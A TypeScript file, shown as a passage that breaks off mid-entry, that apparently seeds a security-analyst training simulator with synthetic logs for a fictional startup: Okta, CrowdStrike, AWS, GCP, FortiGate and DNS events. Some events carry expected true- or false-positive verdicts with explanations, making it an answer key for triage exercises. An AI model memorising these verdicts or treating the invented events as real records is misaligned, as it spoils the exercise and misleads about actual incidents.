/**
 * Company Profiles - each defines a realistic, coherent security architecture.
 * One EDR, one IdP, one cloud provider. No unrealistic product mix.
 *
 * NexaCorp uses BENIGN_EVENTS from the dashboard folder (passed in from page.tsx).
 * All other companies define their own event pools inline.
 */

import type { TelemetryEvent } from "@/lib/sim/types";
import { benignMeetings, meetingPeople } from "@/lib/sim/benignMeetings";
import { benignCloud } from "./benignCloud";
import { winGroupMemberAdd, domainSidFor } from "@/lib/sim/emitters/windowsSecurity";
import { webAccess, type WebSite } from "@/lib/sim/emitters/web";

// The LIGHT half - interfaces, NEXACORP_PROFILE, COMPANY_PROFILES - moved to
// companyProfilesMeta.ts so the dashboard can render from it without pulling the
// heavy event pools below into its first-load JS. Types re-exported here so
// existing `import ... from "@/lib/sim/companyProfiles"` consumers keep working.
export type { CompanyArchitecture, CompanyProfile } from "./companyProfilesMeta";

// ─────────────────────────────────────────────────────────────────────────────
// Company 2 - RocketStack Technologies Ltd.
// CrowdStrike + AWS + Okta + FortiGate. Cloud-native SaaS startup.
// Mostly macOS endpoints. Google Workspace for email.
// ─────────────────────────────────────────────────────────────────────────────

const ROCKETSTACK_EVENTS: TelemetryEvent[] = [
  // ── Okta SSO logins ───────────────────────────────────────────────────────
  {
    id: "rs_okta_001", ts: "2026-05-10T08:03:00.000Z",
    source: "okta", event_type: "auth_success", severity: "informational",
    vendor: "Okta", user_email: "t.levy@rocketstack.io", src_ip: "198.51.100.220",
    user_title: "Backend Engineer",
    hostname: undefined,
    description: "t.levy signed in to Okta (MFA push approved)",
    raw: { "okta.eventType": "user.session.start", "okta.authenticationContext.credentialType": "PASSWORD", "okta.debugContext.debugData.factor": "OKTA_VERIFY_PUSH", "okta.debugContext.debugData.riskLevel": "LOW", "action_result": "allowed", "okta.device.profile.platform": "MacOS", "okta.device.managed": "true" }
  },
  {
    id: "rs_okta_002", ts: "2026-05-10T08:15:00.000Z",
    source: "okta", event_type: "auth_success", severity: "informational",
    vendor: "Okta", user_email: "r.cohen@rocketstack.io", src_ip: "198.51.100.220",
    description: "r.cohen signed in to Okta (TOTP)",
    raw: { "okta.eventType": "user.session.start", "okta.authenticationContext.credentialType": "PASSWORD", "okta.debugContext.debugData.factor": "GOOGLE_OTP", "okta.debugContext.debugData.riskLevel": "LOW", "action_result": "allowed" }
  },
  {
    id: "rs_okta_003", ts: "2026-05-10T09:10:00.000Z",
    source: "okta", event_type: "auth_success", severity: "informational",
    vendor: "Okta", user_email: "s.amir@rocketstack.io", src_ip: "198.51.100.220",
    description: "s.amir signed in to GitHub Enterprise via Okta",
    raw: { "okta.eventType": "app.oauth2.as.token.grant", "okta.target.displayName": "GitHub Enterprise", "okta.debugContext.debugData.riskLevel": "LOW", "action_result": "allowed" }
  },
  {
    id: "rs_okta_004", ts: "2026-05-10T10:45:00.000Z",
    source: "okta", event_type: "mfa_challenge", severity: "low",
    vendor: "Okta", user_email: "n.shapiro@rocketstack.io", src_ip: "198.51.100.220",
    description: "n.shapiro MFA push for Slack approved",
    raw: { "okta.eventType": "user.authentication.auth_via_mfa", "okta.debugContext.debugData.factor": "OKTA_VERIFY_PUSH", "action_result": "allowed" }
  },
  // ── CrowdStrike Falcon (macOS) ────────────────────────────────────────────
  {
    id: "rs_cs_001", ts: "2026-05-10T08:05:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "LAP-007", user_email: "t.levy@rocketstack.io",
    user_title: "Backend Engineer",
    src_ip: "172.16.10.7",
    description: "t.levy ran an npm build task (node process) on LAP-007",
    process: { name: "node", pid: 2341, parent_name: "launchd", parent_pid: 1, user: "t.levy", cmdline: "node /usr/local/lib/node_modules/npm/bin/npm-cli.js run build" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "action_result": "allowed", "process.code_signature.exists": true, "process.code_signature.trusted": true }
  },
  {
    id: "rs_cs_002", ts: "2026-05-10T08:20:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "LAP-012", user_email: "r.cohen@rocketstack.io",
    src_ip: "172.16.10.12",
    description: "Developer opened Terminal (zsh) on LAP-012",
    process: { name: "zsh", pid: 5001, parent_name: "Terminal", parent_pid: 4800, user: "r.cohen", cmdline: "zsh -l" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "action_result": "allowed" }
  },
  {
    id: "rs_cs_003", ts: "2026-05-10T09:00:00.000Z",
    source: "edr", event_type: "av_detection", severity: "low",
    vendor: "CrowdStrike Falcon", hostname: "LAP-003", user_email: "s.amir@rocketstack.io",
    src_ip: "172.16.10.3",
    mitre_technique: "T1204.002", mitre_tactic: "Execution",
    expected_verdict: "tp", is_detection: true,
    description: "Unwanted software detected on LAP-003",
    file: { path: "/Users/s.amir/Downloads/VideoConverter_setup.dmg", sha256: "757408ac2b3f9804bc5f4549f96b689277f2a57177ee79b72a038d60c6c83a3f" },
    raw: { "crowdstrike.event_simpleName": "DetectionSummaryEvent", "threat.name": "PUP.BundleApp", "action_result": "quarantined", "quarantine.status": "quarantined", "crowdstrike.SeverityName": "LOW" }
  },
  {
    id: "rs_cs_004", ts: "2026-05-10T10:30:00.000Z",
    source: "edr", event_type: "net_connection", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "LAP-007", src_ip: "172.16.10.7",
    dst_ip: "140.82.112.6", dst_port: 443,
    network: { domain: "api.github.com", bytes_out: 1240, bytes_in: 5800 },
    description: "Outbound HTTPS connection from LAP-007 to api.github.com - allowed",
    raw: { "crowdstrike.event_simpleName": "NetworkConnectIP4", "crowdstrike.event_platform": "Mac", "destination.ip": "140.82.112.6", "destination.port": "443", "network.protocol": "tcp", "action_result": "allowed" }
  },
  // ── AWS CloudTrail ────────────────────────────────────────────────────────
  {
    id: "rs_aws_001", ts: "2026-05-10T08:30:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "informational",
    vendor: "AWS CloudTrail", user_email: "t.levy@rocketstack.io", src_ip: "198.51.100.220",
    user_title: "Backend Engineer",
    description: "t.levy invoked Lambda prod-data-processor (us-east-1)",
    network: { url: "lambda.us-east-1.amazonaws.com/2015-03-31/functions/prod-data-processor/invocations" },
    raw: { "aws.cloudtrail.eventSource": "lambda.amazonaws.com", "aws.cloudtrail.eventName": "Invoke", "aws.cloudtrail.awsRegion": "us-east-1", "aws.cloudtrail.userIdentity.type": "IAMUser", "aws.cloudtrail.responseElements.status_code": "200", "action_result": "allowed" }
  },
  {
    id: "rs_aws_002", ts: "2026-05-10T09:45:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "informational",
    vendor: "AWS CloudTrail", user_email: "r.cohen@rocketstack.io", src_ip: "198.51.100.220",
    description: "r.cohen listed EC2 instances in the eu-west-1 AWS region",
    raw: { "aws.cloudtrail.eventSource": "ec2.amazonaws.com", "aws.cloudtrail.eventName": "DescribeInstances", "aws.cloudtrail.awsRegion": "eu-west-1", "action_result": "allowed" }
  },
  {
    id: "rs_aws_003", ts: "2026-05-10T11:00:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "informational",
    vendor: "AWS CloudTrail", user_email: undefined, src_ip: undefined,
    description: "The ci-pipeline-role service account read a log file from the rocketstack-prod-logs S3 bucket",
    raw: { "aws.cloudtrail.eventSource": "s3.amazonaws.com", "aws.cloudtrail.eventName": "GetObject", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.user_identity.session_issuer.user_name": "ci-pipeline-role", "aws.cloudtrail.requestParameters.bucketName": "rocketstack-prod-logs", "aws.cloudtrail.requestParameters.key": "ci/build-logs/api/run-4821.log.gz", "action_result": "allowed" }
  },
  // ── Google Cloud audit logs (the data platform) ─────────────────────────────
  // The pipeline's own reads come from inside Google Cloud (gce-internal-ip); people
  // work from the office egress; the Terraform identity from Cloud Build.
  {
    id: "rs_gcp_001", ts: "2026-05-10T02:05:00.000Z",
    source: "cloud_gcp", event_type: "cloud_api_call", severity: "informational",
    vendor: "GCP Cloud Audit Logs", user_email: undefined, src_ip: undefined,
    description: "The data-pipeline-sa service account read a daily export object from the rocketstack-prod-datalake bucket from inside Google Cloud (a Dataflow worker)",
    raw: { "gcp.project.id": "rocketstack-data-prod", "gcp.audit.log_name": "projects/rocketstack-data-prod/logs/cloudaudit.googleapis.com%2Fdata_access", "gcp.audit.service_name": "storage.googleapis.com", "gcp.audit.method_name": "storage.objects.get", "gcp.audit.resource_name": "projects/_/buckets/rocketstack-prod-datalake/objects/exports/daily/2026-05-09/part-00000.parquet", "gcp.audit.resource_type": "gcs_bucket", "gcp.audit.authentication_info.principal_email": "data-pipeline-sa@rocketstack-data-prod.iam.gserviceaccount.com", "gcp.audit.request_metadata.caller_ip": "gce-internal-ip", "gcp.audit.request_metadata.caller_supplied_user_agent": "Apache_Beam_SDK_for_Java/2.56.0 (gzip),gzip(gfe)", "gcp.audit.authorization_info.permission": "storage.objects.get", "gcp.audit.authorization_info.granted": "true", "gcp.audit.severity": "INFO", "action_result": "allowed" }
  },
  {
    id: "rs_gcp_002", ts: "2026-05-10T02:19:00.000Z",
    source: "cloud_gcp", event_type: "cloud_api_call", severity: "informational",
    vendor: "GCP Cloud Audit Logs", user_email: undefined, src_ip: undefined,
    description: "The data-pipeline-sa service account wrote the scheduled aggregate to the rocketstack-prod-datalake bucket from inside Google Cloud",
    raw: { "gcp.project.id": "rocketstack-data-prod", "gcp.audit.log_name": "projects/rocketstack-data-prod/logs/cloudaudit.googleapis.com%2Fdata_access", "gcp.audit.service_name": "storage.googleapis.com", "gcp.audit.method_name": "storage.objects.create", "gcp.audit.resource_name": "projects/_/buckets/rocketstack-prod-datalake/objects/aggregates/2026-05-09/summary.parquet", "gcp.audit.resource_type": "gcs_bucket", "gcp.audit.authentication_info.principal_email": "data-pipeline-sa@rocketstack-data-prod.iam.gserviceaccount.com", "gcp.audit.request_metadata.caller_ip": "gce-internal-ip", "gcp.audit.request_metadata.caller_supplied_user_agent": "Apache_Beam_SDK_for_Java/2.56.0 (gzip),gzip(gfe)", "gcp.audit.authorization_info.permission": "storage.objects.create", "gcp.audit.authorization_info.granted": "true", "gcp.audit.severity": "INFO", "action_result": "allowed" }
  },
  {
    id: "rs_gcp_003", ts: "2026-05-10T02:01:00.000Z",
    source: "cloud_gcp", event_type: "cloud_api_call", severity: "informational",
    vendor: "GCP Cloud Audit Logs", user_email: undefined, src_ip: undefined,
    description: "The data-pipeline-sa service account read the prod-warehouse-dsn secret at the start of its scheduled run, from inside Google Cloud",
    raw: { "gcp.project.id": "rocketstack-data-prod", "gcp.audit.log_name": "projects/rocketstack-data-prod/logs/cloudaudit.googleapis.com%2Fdata_access", "gcp.audit.service_name": "secretmanager.googleapis.com", "gcp.audit.method_name": "google.cloud.secretmanager.v1.SecretManagerService.AccessSecretVersion", "gcp.audit.resource_name": "projects/rocketstack-data-prod/secrets/prod-warehouse-dsn/versions/latest", "gcp.audit.resource_type": "audited_resource", "gcp.audit.authentication_info.principal_email": "data-pipeline-sa@rocketstack-data-prod.iam.gserviceaccount.com", "gcp.audit.request_metadata.caller_ip": "gce-internal-ip", "gcp.audit.request_metadata.caller_supplied_user_agent": "grpc-java-netty/1.64.0,gzip(gfe)", "gcp.audit.authorization_info.permission": "secretmanager.versions.access", "gcp.audit.authorization_info.granted": "true", "gcp.audit.severity": "INFO", "action_result": "allowed" }
  },
  {
    id: "rs_gcp_004", ts: "2026-05-10T10:12:00.000Z",
    source: "cloud_gcp", event_type: "cloud_api_call", severity: "informational",
    vendor: "GCP Cloud Audit Logs", user_email: "t.levy@rocketstack.io", src_ip: "198.51.100.220",
    description: "t.levy listed the Cloud Storage buckets in the rocketstack-data-prod project with gcloud from the office network",
    raw: { "gcp.project.id": "rocketstack-data-prod", "gcp.audit.log_name": "projects/rocketstack-data-prod/logs/cloudaudit.googleapis.com%2Fdata_access", "gcp.audit.service_name": "storage.googleapis.com", "gcp.audit.method_name": "storage.buckets.list", "gcp.audit.resource_name": "projects/rocketstack-data-prod", "gcp.audit.resource_type": "project", "gcp.audit.authentication_info.principal_email": "t.levy@rocketstack.io", "gcp.audit.request_metadata.caller_ip": "198.51.100.220", "gcp.audit.request_metadata.caller_supplied_user_agent": "google-cloud-sdk gcloud/501.0.0 command/gcloud.storage.buckets.list,gzip(gfe)", "gcp.audit.authorization_info.permission": "storage.buckets.list", "gcp.audit.authorization_info.granted": "true", "gcp.audit.severity": "INFO", "action_result": "allowed" }
  },
  {
    id: "rs_gcp_005", ts: "2026-05-10T13:40:00.000Z",
    source: "cloud_gcp", event_type: "cloud_api_call", severity: "informational",
    vendor: "GCP Cloud Audit Logs", user_email: "j.lee@rocketstack.io", src_ip: "198.51.100.220",
    description: "j.lee listed the service accounts in the rocketstack-data-prod project from the office network during an access review",
    raw: { "gcp.project.id": "rocketstack-data-prod", "gcp.audit.log_name": "projects/rocketstack-data-prod/logs/cloudaudit.googleapis.com%2Fdata_access", "gcp.audit.service_name": "iam.googleapis.com", "gcp.audit.method_name": "google.iam.admin.v1.ListServiceAccounts", "gcp.audit.resource_name": "projects/rocketstack-data-prod", "gcp.audit.resource_type": "project", "gcp.audit.authentication_info.principal_email": "j.lee@rocketstack.io", "gcp.audit.request_metadata.caller_ip": "198.51.100.220", "gcp.audit.request_metadata.caller_supplied_user_agent": "google-cloud-sdk gcloud/501.0.0 command/gcloud.iam.service-accounts.list,gzip(gfe)", "gcp.audit.authorization_info.permission": "iam.serviceAccounts.list", "gcp.audit.authorization_info.granted": "true", "gcp.audit.severity": "INFO", "gcp.audit.num_response_items": "14", "action_result": "allowed" }
  },
  {
    id: "rs_gcp_006", ts: "2026-05-10T15:22:00.000Z",
    source: "cloud_gcp", event_type: "cloud_api_call", severity: "informational",
    vendor: "GCP Cloud Audit Logs", user_email: undefined, src_ip: "34.72.140.19",
    description: "The terraform-ci-sa pipeline identity updated the lifecycle rule on the rocketstack-prod-datalake bucket from Cloud Build during a Terraform apply",
    raw: { "gcp.project.id": "rocketstack-data-prod", "gcp.audit.log_name": "projects/rocketstack-data-prod/logs/cloudaudit.googleapis.com%2Factivity", "gcp.audit.service_name": "storage.googleapis.com", "gcp.audit.method_name": "storage.buckets.update", "gcp.audit.resource_name": "projects/_/buckets/rocketstack-prod-datalake", "gcp.audit.resource_type": "gcs_bucket", "gcp.audit.authentication_info.principal_email": "terraform-ci-sa@rocketstack-data-prod.iam.gserviceaccount.com", "gcp.audit.request_metadata.caller_ip": "34.72.140.19", "gcp.audit.request_metadata.caller_supplied_user_agent": "google-cloud-sdk terraform-provider-google/5.38.0", "gcp.audit.authorization_info.permission": "storage.buckets.update", "gcp.audit.authorization_info.granted": "true", "gcp.audit.severity": "NOTICE", "action_result": "allowed" }
  },
  {
    id: "rs_gcp_007", ts: "2026-05-10T15:24:00.000Z",
    source: "cloud_gcp", event_type: "cloud_api_call", severity: "informational",
    vendor: "GCP Cloud Audit Logs", user_email: undefined, src_ip: "34.72.140.19",
    description: "The terraform-ci-sa pipeline identity deleted its previous service-account key from Cloud Build, completing a scheduled key rotation",
    raw: { "gcp.project.id": "rocketstack-data-prod", "gcp.audit.log_name": "projects/rocketstack-data-prod/logs/cloudaudit.googleapis.com%2Factivity", "gcp.audit.service_name": "iam.googleapis.com", "gcp.audit.method_name": "google.iam.admin.v1.DeleteServiceAccountKey", "gcp.audit.resource_name": "projects/rocketstack-data-prod/serviceAccounts/terraform-ci-sa@rocketstack-data-prod.iam.gserviceaccount.com/keys/16b2e571c95372bcefeb18dcd4d1643f74807f42", "gcp.audit.resource_type": "service_account", "gcp.audit.authentication_info.principal_email": "terraform-ci-sa@rocketstack-data-prod.iam.gserviceaccount.com", "gcp.audit.request_metadata.caller_ip": "34.72.140.19", "gcp.audit.request_metadata.caller_supplied_user_agent": "google-cloud-sdk terraform-provider-google/5.38.0", "gcp.audit.authorization_info.permission": "iam.serviceAccountKeys.delete", "gcp.audit.authorization_info.granted": "true", "gcp.audit.severity": "NOTICE", "action_result": "allowed" }
  },
  // ── FortiGate Firewall ────────────────────────────────────────────────────
  {
    id: "rs_fw_001", ts: "2026-05-10T08:10:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "informational",
    vendor: "FortiGate", src_ip: "172.16.10.7", dst_ip: "140.82.121.4", dst_port: 443,
    protocol: "tcp",
    description: "Outbound HTTPS connection from LAP-007 to github.com - allowed",
    raw: { "data.type": "traffic", "data.subtype": "forward", "data.logid": "0000000013", "data.level": "notice", "data.action": "accept", "data.policyid": "42", "data.service": "HTTPS", "data.srccountry": "Reserved", "data.sentbyte": "4096", "data.rcvdbyte": "102400", "action_result": "allowed" }
  },
  {
    id: "rs_fw_002", ts: "2026-05-10T10:05:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "medium",
    vendor: "FortiGate", src_ip: "198.51.100.139", dst_ip: "198.51.100.220", dst_port: 22,
    protocol: "tcp",
    description: "Inbound SSH connection attempt from 198.51.100.139 to 198.51.100.220 denied by policy 1",
    raw: { "data.type": "traffic", "data.subtype": "forward", "data.logid": "0000000015", "data.level": "warning", "data.action": "deny", "data.policyid": "1", "data.service": "SSH", "data.srccountry": "Netherlands", "data.sentbyte": "0", "data.rcvdbyte": "64", "action_result": "blocked" }
  },
  // ── DNS ───────────────────────────────────────────────────────────────────
  {
    id: "rs_dns_001", ts: "2026-05-10T08:07:00.000Z",
    source: "dns", event_type: "dns_query", severity: "informational",
    hostname: "LAP-007", src_ip: "172.16.10.7",
    network: { domain: "registry.npmjs.org" },
    description: "DNS query from LAP-007 for registry.npmjs.org - resolved successfully",
    raw: { "dns.question.name": "registry.npmjs.org", "dns.question.type": "A", "dns.response_code": "NOERROR", "action_result": "allowed" }
  },
  {
    id: "rs_dns_002", ts: "2026-05-10T08:25:00.000Z",
    source: "dns", event_type: "dns_query", severity: "informational",
    hostname: "LAP-012", src_ip: "172.16.10.12",
    network: { domain: "slack.com" },
    description: "DNS query from LAP-012 for slack.com - resolved successfully",
    raw: { "dns.question.type": "A", "dns.response_code": "NOERROR", "action_result": "allowed" }
  },
  {
    id: "rs_dns_003", ts: "2026-05-10T09:20:00.000Z",
    source: "dns", event_type: "dns_query", severity: "informational",
    hostname: "LAP-003", src_ip: "172.16.10.3",
    network: { domain: "api.stripe.com" },
    description: "LAP-003 queried api.stripe.com",
    raw: { "dns.question.type": "A", "dns.response_code": "NOERROR", "action_result": "allowed" }
  },
  // ── Okta - additional events ──────────────────────────────────────────────
  {
    id: "rs_okta_005", ts: "2026-05-10T11:30:00.000Z",
    source: "okta", event_type: "auth_success", severity: "low",
    vendor: "Okta", user_email: "d.shapira@rocketstack.io", src_ip: "198.51.100.142",
    description: "d.shapira signed in from new country (BE)",
    raw: { "okta.eventType": "user.session.start", "okta.authenticationContext.credentialType": "PASSWORD", "okta.debugContext.debugData.factor": "OKTA_VERIFY_PUSH", "okta.debugContext.debugData.riskLevel": "MEDIUM", "okta.client.geographicalContext.country": "Belgium", "okta.debugContext.debugData.behaviors": "New Device=POSITIVE", "action_result": "allowed" }
  },
  {
    id: "rs_okta_006", ts: "2026-05-10T13:05:00.000Z",
    source: "okta", event_type: "role_assignment", severity: "low",
    vendor: "Okta", user_email: "admin@rocketstack.io", src_ip: "198.51.100.220",
    description: "admin added d.shapira to Okta Admins group",
    raw: {
      "okta.eventType": "group.user_membership.add",
      "okta.actor.alternateId": "admin@rocketstack.io",
      "okta.actor.displayName": "RS Admin",
      "okta.actor.type": "User",
      "okta.target.alternateId": "d.shapira@rocketstack.io",
      "okta.target.displayName": "Okta Administrators",
      "okta.target.type": "UserGroup",
      "okta.outcome.result": "SUCCESS",
      "okta.debugContext.debugData.riskLevel": "LOW",
      "action_result": "allowed"
    }
  },
  {
    id: "rs_okta_007", ts: "2026-05-10T14:20:00.000Z",
    source: "okta", event_type: "auth_failure", severity: "medium",
    vendor: "Okta", user_email: "m.ben-david@rocketstack.io", src_ip: "198.51.100.145",
    description: "m.ben-david Okta sign-in denied - device not recognized, source 198.51.100.145 (UA)",
    raw: { "okta.eventType": "user.session.start", "okta.outcome.result": "DENY", "okta.outcome.reason": "Sign-on policy evaluation resulted in DENY", "okta.debugContext.debugData.riskLevel": "HIGH", "okta.debugContext.debugData.behaviors": "New Device=POSITIVE, New Geo-Location=POSITIVE", "okta.client.ipAddress": "198.51.100.145", "okta.client.geographicalContext.country": "Ukraine", "action_result": "blocked" }
  },
  // ── CrowdStrike - additional macOS events ─────────────────────────────────
  {
    id: "rs_cs_005", ts: "2026-05-10T09:40:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "SRV-PROD-001", user_email: "s.amir@rocketstack.io",
    src_ip: "172.16.10.50",
    description: "osqueryd started on SRV-PROD-001 (fleet monitoring)",
    process: { name: "osqueryd", pid: 3300, parent_name: "systemd", parent_pid: 1, user: "root", cmdline: "/usr/bin/osqueryd --flagfile=/etc/osquery/osquery.flags" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "crowdstrike.event_platform": "Lin", "action_result": "allowed" }
  },
  {
    id: "rs_cs_006", ts: "2026-05-10T11:15:00.000Z",
    source: "edr", event_type: "process_create", severity: "low",
    vendor: "CrowdStrike Falcon", hostname: "LAP-007", user_email: "t.levy@rocketstack.io",
    src_ip: "172.16.10.7",
    description: "t.levy ran a migration script on LAP-007",
    process: { name: "python3.12", pid: 4450, path: "/opt/homebrew/bin/python3.12", parent_name: "zsh", parent_pid: 4380, user: "t.levy", cmdline: "python3.12 scripts/migrate_prod_data.py --env prod --dry-run" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "action_result": "allowed" }
  },
  {
    id: "rs_cs_007", ts: "2026-05-10T12:50:00.000Z",
    source: "edr", event_type: "process_create", severity: "informational",
    vendor: "CrowdStrike Falcon", hostname: "LAP-012", user_email: "r.cohen@rocketstack.io",
    src_ip: "172.16.10.12",
    description: "r.cohen cloned internal git repo on LAP-012",
    process: { name: "git", pid: 5580, parent_name: "zsh", parent_pid: 5001, user: "r.cohen", cmdline: "git clone git@github.com:rocketstack/platform-core.git" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "crowdstrike.event_platform": "Mac", "action_result": "allowed" }
  },
  // ── AWS CloudTrail - additional API events ────────────────────────────────
  {
    id: "rs_aws_004", ts: "2026-05-10T09:00:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "low",
    vendor: "AWS CloudTrail", user_email: "d.shapira@rocketstack.io", src_ip: "198.51.100.220",
    description: "d.shapira attached IAMReadOnlyAccess to svc-billing role",
    raw: { "aws.cloudtrail.eventSource": "iam.amazonaws.com", "aws.cloudtrail.eventName": "AttachRolePolicy", "aws.cloudtrail.requestParameters.roleName": "svc-billing", "aws.cloudtrail.requestParameters.policyArn": "arn:aws:iam::aws:policy/IAMReadOnlyAccess", "action_result": "allowed" }
  },
  {
    id: "rs_aws_005", ts: "2026-05-10T10:10:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "low",
    vendor: "AWS CloudTrail", user_email: "t.levy@rocketstack.io", src_ip: "198.51.100.220",
    description: "t.levy modified S3 bucket policy on rocketstack-prod-assets",
    raw: { "aws.cloudtrail.eventSource": "s3.amazonaws.com", "aws.cloudtrail.eventName": "PutBucketPolicy", "aws.cloudtrail.requestParameters.bucketName": "rocketstack-prod-assets", "action_result": "allowed" }
  },
  {
    id: "rs_aws_006", ts: "2026-05-10T13:40:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "medium",
    vendor: "AWS CloudTrail", user_email: "s.amir@rocketstack.io", src_ip: "198.51.100.220",
    description: "s.amir opened a new port on the cloud firewall",
    raw: { "aws.cloudtrail.eventSource": "ec2.amazonaws.com", "aws.cloudtrail.eventName": "AuthorizeSecurityGroupIngress", "aws.cloudtrail.request_parameters.group_id": "sg-0abc12345def", "aws.cloudtrail.request_parameters.ip_protocol": "tcp", "aws.cloudtrail.request_parameters.from_port": "8443", "action_result": "allowed" }
  },
  {
    id: "rs_aws_007", ts: "2026-05-10T15:55:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "informational",
    vendor: "AWS CloudTrail", user_email: "ci-pipeline@rocketstack.io", src_ip: "172.16.30.5",
    description: "ci-pipeline retrieved rocketstack/prod/stripe-key from Secrets Manager",
    raw: { "aws.cloudtrail.eventSource": "secretsmanager.amazonaws.com", "aws.cloudtrail.eventName": "GetSecretValue", "aws.cloudtrail.requestParameters.secretId": "rocketstack/prod/stripe-key", "aws.cloudtrail.userIdentity.type": "AssumedRole", "action_result": "allowed" }
  },
  // ── FortiGate - additional firewall events ────────────────────────────────
  {
    id: "rs_fw_003", ts: "2026-05-10T11:45:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "medium",
    vendor: "FortiGate", src_ip: "172.16.10.7", dst_ip: "1.1.1.1", dst_port: 443,
    protocol: "tcp",
    description: "LAP-007 opened an HTTPS session to 1.1.1.1 that application control identified as DNS.over.HTTPS",
    raw: { "data.type": "utm", "data.subtype": "app-ctrl", "data.level": "warning", "data.action": "pass", "data.service": "HTTPS", "data.app": "DNS.over.HTTPS", "data.appcat": "Network.Service", "data.sentbyte": "2048", "data.rcvdbyte": "6144", "action_result": "allowed" }
  },
  {
    id: "rs_fw_004", ts: "2026-05-10T14:00:00.000Z",
    source: "firewall", event_type: "net_connection", severity: "high",
    vendor: "FortiGate", src_ip: "198.51.100.112", dst_ip: "198.51.100.220", dst_port: 3389,
    protocol: "tcp", expected_verdict: "fp",
    fp_explanation: "Opportunistic internet-wide RDP scanning hits RocketStack's public IP range constantly. The perimeter policy denied the connection before any handshake completed (0 bytes sent), and no other telemetry from this source IP correlates with it - routine background noise, not a targeted or successful attempt.",
    description: "Inbound RDP connection attempt from 198.51.100.112 to 198.51.100.220 - denied by policy 1",
    raw: { "data.type": "traffic", "data.subtype": "forward", "data.logid": "0000000015", "data.level": "warning", "data.action": "deny", "data.policyid": "1", "data.service": "RDP", "data.srccountry": "Germany", "data.sentbyte": "0", "data.rcvdbyte": "60", "action_result": "blocked" }
  },
  // ── DNS - additional query events ─────────────────────────────────────────
  {
    id: "rs_dns_004", ts: "2026-05-10T10:15:00.000Z",
    source: "dns", event_type: "dns_query", severity: "informational",
    hostname: "LAP-007", src_ip: "172.16.10.7",
    network: { domain: "instance-data.ec2.internal" },
    description: "LAP-007 queried instance-data.ec2.internal",
    raw: { "dns.question.name": "instance-data.ec2.internal", "dns.question.type": "A", "dns.response_code": "NOERROR", "dns.answers.data": "169.254.169.254", "action_result": "allowed" }
  },
  {
    id: "rs_dns_005", ts: "2026-05-10T12:00:00.000Z",
    source: "dns", event_type: "dns_query", severity: "informational",
    hostname: "LAP-003", src_ip: "172.16.10.3",
    network: { domain: "app.slack.com" },
    description: "LAP-003 queried app.slack.com",
    raw: { "dns.question.type": "A", "dns.response_code": "NOERROR", "action_result": "allowed" }
  },
  {
    id: "rs_dns_006", ts: "2026-05-10T13:00:00.000Z",
    source: "dns", event_type: "dns_query", severity: "informational",
    hostname: "LAP-012", src_ip: "172.16.10.12",
    network: { domain: "registry.yarnpkg.com" },
    description: "LAP-012 queried registry.yarnpkg.com",
    raw: { "dns.question.type": "A", "dns.response_code": "NOERROR", "action_result": "allowed" }
  },
  // ── False Positive Training Events ────────────────────────────────────────
  {
    id: "rs_fp_001", ts: "2026-05-10T10:20:00.000Z",
    source: "edr", event_type: "process_create", severity: "high",
    vendor: "CrowdStrike Falcon", hostname: "LAP-007", user_email: "t.levy@rocketstack.io",
    src_ip: "172.16.10.7", expected_verdict: "fp",
    fp_explanation: "Engineer ran a Python security script with unusual subprocess args to simulate API load. The command pattern (subprocess with shell=True and os.system calls) matches attacker tooling heuristics, but the script is in the RocketStack internal GitHub repo and was peer-reviewed. No outbound network connections were made.",
    description: "t.levy ran python3 security-load-test.py on LAP-007",
    process: { name: "python3", pid: 5900, path: "/Users/t.levy/src/api-loadtest/.venv/bin/python3", parent_name: "zsh", parent_pid: 5001, user: "t.levy", cmdline: "python3 security-load-test.py --target https://api.rocketstack.io --requests 500 --concurrency 20" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "crowdstrike.event_platform": "Mac", "action_result": "allowed" }
  },
  {
    id: "rs_fp_002", ts: "2026-05-10T11:45:00.000Z",
    source: "cloudtrail", event_type: "cloud_api_call", severity: "medium",
    vendor: "AWS CloudTrail", user_email: "ci-pipeline@rocketstack.io", src_ip: "172.16.30.5",
    expected_verdict: "fp",
    fp_explanation: "The CI/CD pipeline calls GetAuthorizationToken every build to authenticate against the ECR container registry. This is intentional and uses a scoped IAM role (ci-pipeline-role) with minimal permissions. The API is called hundreds of times per day from the same build server - this is normal CI/CD behavior.",
    description: "ci-pipeline GetAuthorizationToken for ECR (normal CI/CD auth)",
    raw: { "aws.cloudtrail.eventSource": "ecr.amazonaws.com", "aws.cloudtrail.eventName": "GetAuthorizationToken", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.user_identity.session_issuer.user_name": "ci-pipeline-role", "action_result": "allowed" }
  },
  {
    id: "rs_fp_003", ts: "2026-05-10T14:30:00.000Z",
    source: "okta", event_type: "auth_success", severity: "medium",
    vendor: "Okta", user_email: "s.amir@rocketstack.io", src_ip: "198.51.100.146",
    expected_verdict: "fp",
    fp_explanation: "s.amir is connecting through RocketStack's office VPN exit node in Amsterdam (198.51.100.146). The IP is the egress of the company's ZeroTier mesh - it appears foreign because the VPN exit is in the Netherlands, but all employees use this IP when tunneling. Okta recognized the device as compliant and MFA was approved.",
    description: "s.amir authenticated via RocketStack VPN from Netherlands exit IP - known egress node",
